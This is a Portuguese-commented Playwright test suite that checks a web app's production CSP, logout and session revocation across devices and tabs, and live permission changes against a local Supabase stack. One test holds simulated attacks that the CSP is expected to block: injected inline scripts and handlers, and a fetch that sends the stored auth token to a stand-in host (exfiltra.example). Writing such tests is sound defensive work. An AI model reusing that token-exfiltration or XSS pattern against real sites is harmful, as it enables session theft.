// E00-S47 (ADR-1720) — lacunas de sessão da avaliação de 06/12/2026, provadas no navegador contra
// o Supabase LOCAL (GoTrue + PostgREST + o gate `public.sso_verificar_sessao` de verdade), com o
// BUILD de produção servido com a CSP do `_headers` que o próprio build gerou.
//
//  1. CSP: app entra sem violação (rota profunda também recebe o header), tema escuro antes da
//     primeira pintura, fonte carregada; script/handler inline, pacote não listado do CDN e envio
//     do token para fora são bloqueados.
//  2. CSP × pdf.js (com worker) e SheetJS reais, pelos mesmos URLs e opções do app; áudio por URL
//     assinada do Storage (media-src), como o do Atendimento, sem abrir o módulo.
//  3. "Sair" derruba o access token e o refresh na hora; o outro dispositivo cai no login na
//     próxima ação, com a mensagem neutra; outra ABA com a mesma sessão sai sem ação nenhuma.
//  4. Trocar permissão pela tela e trocar o papel valem no PRÓXIMO pedido, sem erro e sem
//     novo login: o gate aplica os claims vigentes ao token antigo.
//  5. (com SESSAO_APP_ANTIGO) o MESMO cenário no front da origin/main: a migration é compatível
//     com o front já publicado (nenhum 401 por troca de papel).
//
// Uso (raiz do repo, stack local de pé):
//   cd apps/web && VITE_SUPABASE_URL=$API_URL VITE_SUPABASE_ANON_KEY=$ANON_KEY \
//     SESSAO_SERVICE_KEY=$SERVICE_ROLE_KEY SESSAO_DB_CONTAINER=supabase_db_<project_id> \
//     [SESSAO_APP_ANTIGO=http://127.0.0.1:<porta do build da origin/main>] \
//     pnpm exec playwright test -c playwright.sessao-isolado.config.ts
// Atores sintéticos com senha aleatória; nada toca produção, Auvo ou Atendimento.
import { execFileSync } from "node:child_process";
import { randomBytes, randomUUID } from "node:crypto";
import { readFileSync } from "node:fs";
import { type BrowserContext, type Page, expect, test } from "@playwright/test";
import { PDFDocument, StandardFonts } from "pdf-lib";
import { CDN_PDFJS, CDN_SHEETJS, cspDoArquivoHeaders } from "../src/config/csp";

const API = process.env.VITE_SUPABASE_URL as string;
const ANON = process.env.VITE_SUPABASE_ANON_KEY as string;
const SERVICE = process.env.SESSAO_SERVICE_KEY as string;
const DB = process.env.SESSAO_DB_CONTAINER as string;
const APP_ANTIGO = process.env.SESSAO_APP_ANTIGO ?? "";
const DIST = process.env.SESSAO_DIST ?? "node_modules/.cache/sessao-csp-dist";

// A CSP esperada é a do `_headers` que o build gerou (o arquivo que o Netlify publica). Lida
// dentro do teste: na coleta dos testes o build ainda não rodou.
const cspDoBuild = () => cspDoArquivoHeaders(readFileSync(`${DIST}/_headers`, "utf8"));

function sql(texto: string): string {
  return execFileSync(
    "docker",
    ["exec", "-i", DB, "psql", "-U", "postgres", "-At", "-v", "ON_ERROR_STOP=1"],
    {
      input: texto,
    },
  )
    .toString()
    .trim();
}

interface Ator {
  id: string;
  email: string;
  senha: string;
  nome: string;
}

async function criarAtor(papel: string, nomeBase: string): Promise<Ator> {
  const sufixo = randomUUID().slice(0, 8);
  const email = `s47-${papel}-${sufixo}@example.test`;
  const nome = `${nomeBase} ${sufixo}`;
  const senha = `${randomBytes(18).toString("hex")}aA1!`;
  const r = await fetch(`${API}/auth/v1/admin/users`, {
    method: "POST",
    headers: {
      apikey: SERVICE,
      Authorization: `Bearer ${SERVICE}`,
      "Content-Type": "application/json",
    },
    body: JSON.stringify({ email, password: senha, email_confirm: true }),
  });
  const u = (await r.json()) as { id?: string };
  if (!u.id) throw new Error(`Ator não criado: ${JSON.stringify(u)}`);
  sql(`select config.provisionar_usuario('${u.id}','${papel}','${nome}');`);
  return { id: u.id, email, senha, nome };
}

async function rest(caminho: string, token: string, init: RequestInit = {}) {
  const r = await fetch(`${API}/rest/v1${caminho}`, {
    ...init,
    headers: {
      apikey: ANON,
      Authorization: `Bearer ${token}`,
      "Accept-Profile": "config",
      "Content-Profile": "config",
      "Content-Type": "application/json",
      ...(init.headers as Record<string, string> | undefined),
    },
  });
  const texto = await r.text();
  let json: { code?: string } | null = null;
  try {
    json = JSON.parse(texto);
  } catch {
    /* corpo não-JSON */
  }
  return { status: r.status, code: json?.code };
}
const lerPerfil = (token: string, ator: Ator) =>
  rest(`/usuarios?select=papel&user_id=eq.${ator.id}`, token);

function claims(token: string): Record<string, unknown> {
  return JSON.parse(Buffer.from(token.split(".")[1], "base64url").toString("utf8"));
}

/** Registra as violações de CSP da página e confere que o header de produção chegou. */
async function comCsp(context: BrowserContext) {
  await context.addInitScript(() => {
    const w = window as typeof window & { __violacoes?: string[] };
    w.__violacoes = [];
    document.addEventListener("securitypolicyviolation", (e) => {
      w.__violacoes?.push(`${e.effectiveDirective} ${e.blockedURI}`);
    });
  });
}
const violacoes = (page: Page) =>
  page.evaluate(() => (window as typeof window & { __violacoes?: string[] }).__violacoes ?? []);

async function entrarPelaTela(page: Page, ator: Ator) {
  await page.goto("/login");
  await page.locator("#email").fill(ator.email);
  await page.locator("#password").fill(ator.senha);
  await page.getByRole("button", { name: "Entrar" }).click();
  await expect(page).not.toHaveURL(/\/login/, { timeout: 20_000 });
  await expect(page.getByText("Carregando sessão...")).not.toBeVisible({ timeout: 20_000 });
}

async function tokenDaPagina(page: Page): Promise<{ access: string; refresh: string }> {
  return page.evaluate(() => {
    const chave = Object.keys(localStorage).find((k) => /^sb-.*-auth-token$/.test(k));
    const s = JSON.parse(localStorage.getItem(chave ?? "") ?? "{}");
    return { access: s.access_token, refresh: s.refresh_token };
  });
}

let admin: Ator;
let colab: Ator;
let colab2: Ator;

test.beforeAll(async () => {
  if (!API || !ANON || !SERVICE || !DB)
    throw new Error("Defina VITE_SUPABASE_URL/ANON_KEY, SESSAO_SERVICE_KEY e SESSAO_DB_CONTAINER");
  admin = await criarAtor("superadmin", "[TESTE] Admin S47");
  colab = await criarAtor("colaborador", "[TESTE] Colaborador S47");
  colab2 = await criarAtor("colaborador", "[TESTE] Colaborador S47 Permissao");
  sql(`insert into config.usuario_modulos(user_id, modulo, nivel) values
         ('${colab.id}','pcm','leitura'), ('${colab2.id}','pcm','leitura');`);
});

/** Pedidos ao Supabase que voltaram 401 nesta página (para provar "nenhum erro"). */
function registrar401(page: Page): string[] {
  const lista: string[] = [];
  page.on("response", (r) => {
    if (r.url().startsWith(API) && r.status() === 401) lista.push(r.url());
  });
  return lista;
}

async function claimsVigentesComToken(token: string) {
  const r = await fetch(`${API}/rest/v1/rpc/sso_claims_vigentes`, {
    method: "POST",
    headers: { apikey: ANON, Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
    body: "{}",
  });
  return { status: r.status, corpo: (await r.json()) as Record<string, unknown> };
}

test("CSP de produção: entra sem violação; inline, CDN não listado e exfiltração são bloqueados", async ({
  context,
  page,
}) => {
  const CSP = cspDoBuild();
  await comCsp(context);
  await context.addInitScript(() => {
    if (!sessionStorage.getItem("tema-ok")) {
      localStorage.setItem("sinergica-so-theme", "dark");
      sessionStorage.setItem("tema-ok", "1");
    }
  });
  const doc = await page.goto("/login");
  expect(doc?.headers()["content-security-policy"], "documento servido com a CSP do _headers").toBe(
    CSP,
  );
  expect(CSP).toContain(`connect-src 'self' ${new URL(API).origin} `);
  expect(CSP).not.toContain("*.supabase.co");
  const profunda = await page.request.get("/pcm/ordens/qualquer-coisa");
  expect(profunda.headers()["content-security-policy"], "rota profunda da SPA também").toBe(CSP);
  expect(
    await page.evaluate(() => document.documentElement.getAttribute("data-theme")),
    "tema escuro aplicado pelo script externo antes do app",
  ).toBe("dark");

  await entrarPelaTela(page, colab);
  await page.waitForLoadState("networkidle");
  expect(await violacoes(page), "o app legítimo não viola a CSP").toEqual([]);
  await expect
    .poll(() =>
      page.evaluate(() => document.querySelector("link[data-fonte-adiada]")?.getAttribute("media")),
    )
    .toBe("all");
  await expect
    .poll(
      () =>
        page.evaluate(async () => {
          const [poppins, saira] = await Promise.all([
            document.fonts.load("600 16px Poppins"),
            document.fonts.load("600 16px Saira"),
          ]);
          return poppins.length > 0 && saira.length > 0;
        }),
      { message: "fontes do Google baixadas sob a CSP", timeout: 15_000 },
    )
    .toBe(true);
  expect(await violacoes(page), "nem a fonte viola a CSP").toEqual([]);

  const resultado = await page.evaluate(async () => {
    const w = window as typeof window & { __xss?: number };
    const s = document.createElement("script");
    s.textContent = "window.__xss = 1";
    document.body.appendChild(s);
    const div = document.createElement("div");
    div.innerHTML = '<img src="data:," onerror="window.__xss = 2">';
    document.body.appendChild(div);
    await import(
      /* @vite-ignore */ "https://cdn.jsdelivr.net/npm/pacote-qualquer@1.0.0/index.mjs"
    ).catch(() => null);
    await new Promise((ok) => setTimeout(ok, 300));
    const chave = Object.keys(localStorage).find((k) => /^sb-.*-auth-token$/.test(k)) ?? "";
    let exfiltrou = true;
    try {
      await fetch(
        `https://exfiltra.example/roubo?t=${encodeURIComponent(localStorage.getItem(chave) ?? "")}`,
        {
          mode: "no-cors",
        },
      );
    } catch {
      exfiltrou = false;
    }
    let outroSupabase = true;
    try {
      await fetch("https://outro-projeto.supabase.co/rest/v1/", { mode: "no-cors" });
    } catch {
      outroSupabase = false;
    }
    return { xss: w.__xss ?? null, exfiltrou, outroSupabase };
  });
  expect(resultado.xss, "script e handler inline injetados não rodam").toBeNull();
  expect(resultado.exfiltrou, "fetch para fora do Supabase é bloqueado").toBe(false);
  expect(resultado.outroSupabase, "outro projeto Supabase também é bloqueado").toBe(false);
  const v = await violacoes(page);
  expect(v.some((x) => x.startsWith("script-src-elem inline"))).toBe(true);
  expect(v.some((x) => x.includes("pacote-qualquer"))).toBe(true);
  expect(v.some((x) => x.startsWith("connect-src https://exfiltra.example"))).toBe(true);
  expect(v.some((x) => x.includes("outro-projeto.supabase.co"))).toBe(true);
});

test("CSP × pdf.js (com worker) e SheetJS reais, pelos mesmos URLs e opções do app", async ({
  context,
  page,
}) => {
  await comCsp(context);
  const avisos: string[] = [];
  page.on("console", (m) => avisos.push(m.text()));
  await page.goto("/login");

  const pdf = await PDFDocument.create();
  const pagina = pdf.addPage([300, 200]);
  pagina.drawText("Laudo S47 teste", {
    x: 20,
    y: 100,
    font: await pdf.embedFont(StandardFonts.Helvetica),
  });
  const pdfBase64 = Buffer.from(await pdf.save()).toString("base64");

  const r = await page.evaluate(
    async ({ pdfBase64, cdnPdf, cdnXlsx }) => {
      // Mesmo caminho de InspecoesPage.carregarPdfJs/extrairTextoPdfOuTexto.
      const url = `${cdnPdf}build/pdf.min.mjs`;
      // biome-ignore lint/suspicious/noExplicitAny: biblioteca do CDN sem tipos
      const pdfjs: any = await import(/* @vite-ignore */ url);
      pdfjs.GlobalWorkerOptions.workerSrc = `${cdnPdf}build/pdf.worker.min.mjs`;
      const bytes = Uint8Array.from(atob(pdfBase64), (c) => c.charCodeAt(0));
      const doc = await pdfjs.getDocument({ data: bytes, isEvalSupported: false }).promise;
      const texto = (await (await doc.getPage(1)).getTextContent()).items
        .map((i: { str: string }) => i.str)
        .join(" ");
      // Mesmo caminho de lib/sheetjs.ts (script do CDN).
      await new Promise<void>((ok, falha) => {
        const s = document.createElement("script");
        s.src = `${cdnXlsx}dist/xlsx.full.min.js`;
        s.onload = () => ok();
        s.onerror = () => falha(new Error("SheetJS não carregou"));
        document.head.appendChild(s);
      });
      // biome-ignore lint/suspicious/noExplicitAny: global do SheetJS
      const XLSX = (window as any).XLSX;
      const wb = XLSX.utils.book_new();
      XLSX.utils.book_append_sheet(
        wb,
        XLSX.utils.aoa_to_sheet([
          ["ativo", "qtd"],
          ["Bomba S47", 3],
        ]),
        "A",
      );
      const lido = XLSX.read(XLSX.write(wb, { type: "array", bookType: "xlsx" }), {
        type: "array",
      });
      const linhas = XLSX.utils.sheet_to_json(lido.Sheets.A, { header: 1 });
      return { texto, linhas };
    },
    { pdfBase64, cdnPdf: CDN_PDFJS, cdnXlsx: CDN_SHEETJS },
  );
  expect(r.texto).toContain("Laudo S47 teste");
  expect(r.linhas).toEqual([
    ["ativo", "qtd"],
    ["Bomba S47", 3],
  ]);
  expect(await violacoes(page), "pdf.js, worker e SheetJS sem violação").toEqual([]);
  expect(
    avisos.filter((a) => /fake worker/i.test(a)),
    "pdf.js usou worker de verdade",
  ).toEqual([]);
});

/** WAV PCM de 0,2 s (silêncio) — fixture de áudio sem dado real. */
function wavSilencio(): Buffer {
  const amostras = 1600;
  const b = Buffer.alloc(44 + amostras * 2);
  b.write("RIFF", 0);
  b.writeUInt32LE(36 + amostras * 2, 4);
  b.write("WAVEfmt ", 8);
  b.writeUInt32LE(16, 16);
  b.writeUInt16LE(1, 20);
  b.writeUInt16LE(1, 22);
  b.writeUInt32LE(8000, 24);
  b.writeUInt32LE(16000, 28);
  b.writeUInt16LE(2, 32);
  b.writeUInt16LE(16, 34);
  b.write("data", 36);
  b.writeUInt32LE(amostras * 2, 40);
  return b;
}

test("CSP × áudio por URL assinada do Storage (como o do Atendimento), sem abrir o módulo", async ({
  context,
  page,
}) => {
  const bucket = `s47-midia-${randomUUID().slice(0, 8)}`;
  const admin = { apikey: SERVICE, Authorization: `Bearer ${SERVICE}` };
  const criar = await fetch(`${API}/storage/v1/bucket`, {
    method: "POST",
    headers: { ...admin, "Content-Type": "application/json" },
    body: JSON.stringify({ id: bucket, name: bucket, public: false }),
  });
  expect(criar.status, "bucket temporário criado").toBeLessThan(300);
  try {
    const subir = await fetch(`${API}/storage/v1/object/${bucket}/audio.wav`, {
      method: "POST",
      headers: { ...admin, "Content-Type": "audio/wav" },
      body: wavSilencio(),
    });
    expect(subir.status).toBeLessThan(300);
    const assinar = await fetch(`${API}/storage/v1/object/sign/${bucket}/audio.wav`, {
      method: "POST",
      headers: { ...admin, "Content-Type": "application/json" },
      body: JSON.stringify({ expiresIn: 120 }),
    });
    const { signedURL } = (await assinar.json()) as { signedURL: string };
    const urlAssinada = `${API}/storage/v1${signedURL}`;

    await comCsp(context);
    await page.goto("/login");
    const tocar = (url: string) =>
      page.evaluate(
        (src) =>
          new Promise<string>((ok) => {
            const a = document.createElement("audio");
            a.onloadedmetadata = () => ok(`ok ${a.duration.toFixed(1)}`);
            a.onerror = () => ok("erro");
            a.src = src;
            document.body.appendChild(a);
            setTimeout(() => ok("tempo"), 8000);
          }),
        url,
      );
    expect(await tocar(urlAssinada), "áudio do Storage carrega sob a CSP").toBe("ok 0.2");
    expect(await violacoes(page), "sem violação de media-src").toEqual([]);
    expect(await tocar("https://midia-de-fora.example/a.wav")).toBe("erro");
    expect(
      (await violacoes(page)).some((v) => v.startsWith("media-src https://midia-de-fora.example")),
    ).toBe(true);
  } finally {
    await fetch(`${API}/storage/v1/bucket/${bucket}/empty`, { method: "POST", headers: admin });
    await fetch(`${API}/storage/v1/bucket/${bucket}`, { method: "DELETE", headers: admin });
  }
});

test("Sair derruba o access token na hora; o outro dispositivo cai no login na próxima ação", async ({
  browser,
}) => {
  const ctxA = await browser.newContext();
  const ctxB = await browser.newContext();
  await comCsp(ctxA);
  await comCsp(ctxB);
  const page = await ctxA.newPage();
  const outro = await ctxB.newPage();
  await entrarPelaTela(outro, colab);
  await entrarPelaTela(page, colab);
  const { access, refresh } = await tokenDaPagina(page);
  expect(claims(access).session_id).toBeTruthy();
  expect((await lerPerfil(access, colab)).status, "antes de sair, o token lê a API").toBe(200);

  // O app volta ao login na hora e encerra a sessão no servidor em paralelo: espera o /logout.
  const logout = page.waitForResponse((r) => r.url().includes("/auth/v1/logout"));
  await page.getByTitle("Sair").click();
  await expect(page).toHaveURL(/\/login/, { timeout: 15_000 });
  expect((await logout).status()).toBe(204);

  expect(
    await lerPerfil(access, colab),
    "o MESMO access token, ainda não expirado, é negado",
  ).toEqual({
    status: 401,
    code: "sessao_revogada",
  });
  const r = await fetch(`${API}/auth/v1/token?grant_type=refresh_token`, {
    method: "POST",
    headers: { apikey: ANON, "Content-Type": "application/json" },
    body: JSON.stringify({ refresh_token: refresh }),
  });
  expect(r.status, "o refresh token também não renova").toBeGreaterThanOrEqual(400);

  // signOut do supabase-js é global: o outro dispositivo cai na próxima ação, com aviso neutro.
  await outro.reload();
  await expect(outro).toHaveURL(/\/login/, { timeout: 15_000 });
  await expect(outro.getByText(/Sua sessão foi encerrada/)).toBeVisible();
  await ctxA.close();
  await ctxB.close();
});

test("Duas abas com a MESMA sessão: uma recebe 401, a outra volta ao login sem nenhuma ação", async ({
  context,
}) => {
  await comCsp(context);
  const aba1 = await context.newPage();
  await entrarPelaTela(aba1, colab);
  const aba2 = await context.newPage();
  await aba2.goto("/");
  await expect(aba2).not.toHaveURL(/\/login/, { timeout: 15_000 });
  // A aba 2 fica sem rede para o Supabase: não recebe 401 nenhum. Só o evento de armazenamento
  // (a aba 1 removendo a sessão compartilhada) pode tirá-la da sessão.
  const pedidosAba2: string[] = [];
  await aba2.route(`${API}/**`, (rota) => {
    pedidosAba2.push(rota.request().url());
    return rota.abort();
  });
  const { access } = await tokenDaPagina(aba1);
  // Sessão encerrada no servidor (como "Sair" em outro dispositivo ou revogação).
  sql(`delete from auth.sessions where id = '${claims(access).session_id}';`);

  // Só a aba 1 age: o próximo pedido dela recebe 401 e encerra a sessão local compartilhada.
  await aba1.reload();
  await expect(aba1).toHaveURL(/\/login/, { timeout: 15_000 });
  // A aba 2 não faz nada: o evento de armazenamento a tira da sessão.
  await expect(aba2.getByText(/Sua sessão foi encerrada/)).toBeVisible({ timeout: 15_000 });
  await expect(aba2).toHaveURL(/\/login/, { timeout: 15_000 });
  expect(await tokenDaPagina(aba2)).toEqual({ access: undefined, refresh: undefined });
});

async function trocarPermissaoPelaTela(pAdmin: Page, alvo: Ator) {
  await pAdmin.getByRole("button", { name: "Configurações" }).click();
  await pAdmin.getByRole("button", { name: "Usuários", exact: true }).click();
  const linha = pAdmin
    .locator("div", { hasText: alvo.nome })
    .filter({ has: pAdmin.getByRole("button", { name: "Trocar permissão" }) })
    .last();
  await linha.getByRole("button", { name: "Trocar permissão" }).click();
  const modal = pAdmin.getByRole("dialog");
  await modal
    .locator("div", { hasText: /^Financeiro/ })
    .filter({ has: pAdmin.getByRole("button", { name: "Leitura" }) })
    .last()
    .getByRole("button", { name: "Leitura" })
    .click();
  await modal.getByRole("button", { name: "Salvar" }).click();
  await expect(modal).not.toBeVisible({ timeout: 15_000 });
}

test("Trocar permissão pela tela e trocar o papel valem no próximo pedido, sem erro e sem novo login", async ({
  browser,
}) => {
  const ctxColab = await browser.newContext();
  const ctxAdmin = await browser.newContext();
  await comCsp(ctxColab);
  await comCsp(ctxAdmin);
  const pColab = await ctxColab.newPage();
  const pAdmin = await ctxAdmin.newPage();
  const erros401 = registrar401(pColab);

  await entrarPelaTela(pColab, colab2);
  const t1 = (await tokenDaPagina(pColab)).access;
  expect(claims(t1).user_modulos).toEqual({ pcm: "leitura" });

  await entrarPelaTela(pAdmin, admin);
  await trocarPermissaoPelaTela(pAdmin, colab2);

  // O MESMO token antigo, sem renovar: o banco já decide pelos módulos vigentes.
  const vigentes = await claimsVigentesComToken(t1);
  expect(vigentes.status).toBe(200);
  expect(vigentes.corpo.user_modulos).toEqual({ pcm: "leitura", financeiro: "leitura" });
  expect((await lerPerfil(t1, colab2)).status, "token antigo segue lendo (sem 401)").toBe(200);

  // Papel: não há tela que troque (só na criação); vai pela API como o superadmin.
  const tAdmin = (await tokenDaPagina(pAdmin)).access;
  const troca = await rest(`/usuarios?user_id=eq.${colab2.id}`, tAdmin, {
    method: "PATCH",
    body: JSON.stringify({ papel: "supervisor" }),
  });
  expect(troca.status, "superadmin troca o papel").toBeLessThan(300);
  expect((await claimsVigentesComToken(t1)).corpo.user_role).toBe("supervisor");

  // O colaborador segue usando o app, sem 401 e sem voltar ao login.
  await pColab.reload();
  await pColab.waitForLoadState("networkidle");
  await expect(pColab).not.toHaveURL(/\/login/);
  expect(erros401, "nenhum 401 na página do usuário afetado").toEqual([]);
  expect(await violacoes(pColab)).toEqual([]);
  await ctxColab.close();
  await ctxAdmin.close();
});

test("Compatibilidade: o front da origin/main (sem nada novo) não quebra com o gate novo", async ({
  browser,
}) => {
  test.skip(!APP_ANTIGO, "defina SESSAO_APP_ANTIGO com o build da origin/main servido localmente");
  const ator = await criarAtor("colaborador", "[TESTE] Colaborador S47 Front Antigo");
  sql(
    `insert into config.usuario_modulos(user_id, modulo, nivel) values ('${ator.id}','pcm','leitura');`,
  );
  const ctx = await browser.newContext({ baseURL: APP_ANTIGO });
  const ctx2 = await browser.newContext({ baseURL: APP_ANTIGO });
  const p = await ctx.newPage();
  const erros401 = registrar401(p);
  await entrarPelaTela(p, ator);

  // Troca de módulos e de papel com a página aberta: próximo pedido sem 401, sem sair do app.
  sql(`insert into config.usuario_modulos(user_id, modulo, nivel) values ('${ator.id}','financeiro','leitura');
       update config.usuarios set papel = 'supervisor' where user_id = '${ator.id}';`);
  await p.reload();
  await p.waitForLoadState("networkidle");
  await expect(p).not.toHaveURL(/\/login/);
  expect(erros401, "front antigo: nenhum 401 por troca de papel/módulos").toEqual([]);

  // Logout em outro dispositivo: o front antigo já tratava sessao_revogada (E00-S27) e cai no login.
  const p2 = await ctx2.newPage();
  await entrarPelaTela(p2, ator);
  const logout = p2.waitForResponse((r) => r.url().includes("/auth/v1/logout"));
  await p2.getByTitle("Sair").click();
  await logout;
  await p.reload();
  await expect(p).toHaveURL(/\/login/, { timeout: 15_000 });
  await ctx.close();
  await ctx2.close();
});
